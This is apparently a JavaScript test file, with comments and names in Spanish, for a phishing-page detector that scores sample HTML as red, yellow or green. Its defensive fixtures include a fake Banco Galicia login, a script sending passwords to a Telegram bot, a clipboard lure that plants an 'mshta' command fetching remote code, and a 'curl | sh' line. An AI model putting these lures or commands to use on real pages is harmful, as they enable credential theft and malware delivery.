import assert from 'node:assert/strict'
import { describe, test } from 'node:test'
import { leerPagina } from '../../../supabase/functions/safelink-enriquecer/pagina.js'
import { analizar, combinarConEnriquecimiento } from './analisis.js'
import { loQuePideLaPagina, marcaDeLaPagina, senalesDeLaPagina } from './senalesPagina.js'

function revisar(url, html, datos = {}) {
  const local = analizar(url)
  return combinarConEnriquecimiento(local, { destino: url, cadena: [url], dominio: local.dominio, edad_dias: 2000, ...leerPagina(html, url), ...datos })
}

const idsDe = (resultado) => resultado.senales.filter((senal) => senal.puntos > 0).map((senal) => senal.id)

describe('páginas que engañan', () => {
  test('copia el ingreso de un banco: rojo', () => {
    const resultado = revisar(
      'https://ingreso-clientes.example.net/',
      '<title>Ingresar</title><img class="logo" alt="Banco Galicia" src="https://www.galicia.ar/logo.svg"><form><input type="password"></form>',
    )
    assert.equal(resultado.nivel, 'rojo')
    assert.deepEqual(idsDe(resultado).filter((id) => /marca|imagenes/.test(id)), ['pide_clave_con_marca', 'imagenes_del_oficial'])
    assert.match(resultado.motivos.join(' '), /se presenta como Banco Galicia/)
  })

  test('guardó la página del organismo: rojo', () => {
    const resultado = revisar('https://tramites.example.net/', '<!-- saved from url=(0024)https://www.anses.gob.ar/ --><title>Mi trámite</title><input type="password">')
    assert.equal(resultado.nivel, 'rojo')
    assert.ok(idsDe(resultado).includes('copia_del_oficial'))
  })

  test('pide la tarjeta para entregar un paquete', () => {
    const html = '<title>Correo Argentino - Pagar envío</title><input name="cc-number"><input name="cvv">'
    const resultado = revisar('https://entregas.example.net/', html)
    assert.equal(resultado.nivel, 'amarillo')
    assert.match(resultado.motivos.join(' '), /los datos de una tarjeta y el título menciona Correo Argentino/)
    assert.equal(revisar('https://entregas.example.net/', html, { edad_dias: 4 }).nivel, 'rojo')
  })

  test('manda la clave a un chat de Telegram: rojo', () => {
    const resultado = revisar('https://acceso.example.net/', '<title>Correo</title><input type="password"><script>fetch("https://api.telegram.org/bot1:A/sendMessage")</script>')
    assert.equal(resultado.nivel, 'rojo')
    assert.ok(idsDe(resultado).includes('manda_a_un_chat'))
  })

  test('hace pegar una orden: rojo', () => {
    const resultado = revisar('https://verificar.example.net/', '<p>Apretá Windows + R y pegá con Ctrl + V</p><script>navigator.clipboard.writeText("mshta https://x.example.org")</script>')
    assert.equal(resultado.nivel, 'rojo')
  })

  test('pide una clave desde una página armada gratis: precaución', () => {
    const resultado = revisar('https://mi-cuenta-ya.weebly.com/', '<title>Acceso</title><input type="password">')
    assert.equal(resultado.nivel, 'amarillo')
    assert.match(resultado.motivos.join(' '), /armada con weebly\.com/)
  })

  test('mete adentro el sitio de otro', () => {
    const resultado = revisar('https://novedades.example.net/', '<iframe src="https://galicia-seguridad-clientes.xyz/" style="width:100%;height:100%"></iframe>')
    assert.equal(resultado.nivel, 'rojo')
    assert.match(resultado.motivos.join(' '), /Toda la página es otro sitio metido adentro/)
  })
})

describe('páginas reales que se parecen', () => {
  const sanas = {
    'una tienda con cuentas y logos de pago': [
      'https://zapateria.example.com/cuenta',
      '<title>Mi cuenta - Zapatería</title><img alt="Logo Zapatería" src="/logo.png"><form action="/entrar"><input type="password"></form><img alt="Logo Mercado Pago" src="https://http2.mlstatic.com/mp.png"><img alt="logo visa" src="/visa.png">',
    ],
    'un ingreso con botones de Google y Facebook': [
      'https://club.example.com/ingresar',
      '<title>Ingresar</title><h1>Entrá con Google o con tu correo</h1><img alt="Google logo" src="https://www.gstatic.com/g.svg"><input type="password">',
    ],
    'una nota sobre un banco': ['https://diario.example.com/nota', '<title>El Banco Galicia lanzó una app</title><h1>El Banco Galicia lanzó una app</h1><p>Nunca des tu clave.</p>'],
    'una guía que muestra un comando': ['https://documentos.example.com/', '<title>Instalar</title><pre>curl -fsSL https://x.example.com | sh</pre><p>Pegá el comando en la terminal.</p>'],
    'una suscripción a un boletín': ['https://revista.example.com/', '<title>Revista</title><form action="https://revista.us2.list-manage.com/subscribe"><input name="email"></form>'],
    'el sitio oficial con su propio ingreso': ['https://www.galicia.ar/ingreso', '<title>Banco Galicia</title><img class="logo" alt="Banco Galicia" src="/logo.png"><input type="password">'],
  }
  for (const [nombre, [url, html]] of Object.entries(sanas)) {
    test(nombre, () => {
      const resultado = revisar(url, html)
      assert.equal(resultado.nivel, 'verde', `${idsDe(resultado)}`)
    })
  }
})

test('marcaDeLaPagina', () => {
  assert.deepEqual(marcaDeLaPagina({ titulo: 'Netflix' }), { nombre: 'Netflix', donde: 'titulo' })
  assert.deepEqual(marcaDeLaPagina({ encabezado: 'Hola · Mercado Pago' }), { nombre: 'Mercado Pago', donde: 'encabezado' })
  assert.equal(marcaDeLaPagina({ encabezado: 'Pagá con Mercado Pago' }), null)
  assert.equal(marcaDeLaPagina({ logo: 'Google' }), null)
  assert.equal(marcaDeLaPagina({}), null)
  assert.equal(marcaDeLaPagina(), null)
})

test('loQuePideLaPagina', () => {
  assert.equal(loQuePideLaPagina({ formulario_clave: true, formulario_tarjeta: true }), 'una clave y los datos de una tarjeta')
  assert.equal(loQuePideLaPagina({}), '')
  assert.equal(loQuePideLaPagina(null), '')
})

test('una respuesta vieja del servidor, sin los datos nuevos, no rompe nada', () => {
  assert.deepEqual(senalesDeLaPagina({ titulo: 'Panadería' }), [])
  assert.equal(senalesDeLaPagina({ titulo: 'Netflix', formulario_clave: true })[0].id, 'pide_clave_con_marca')
})
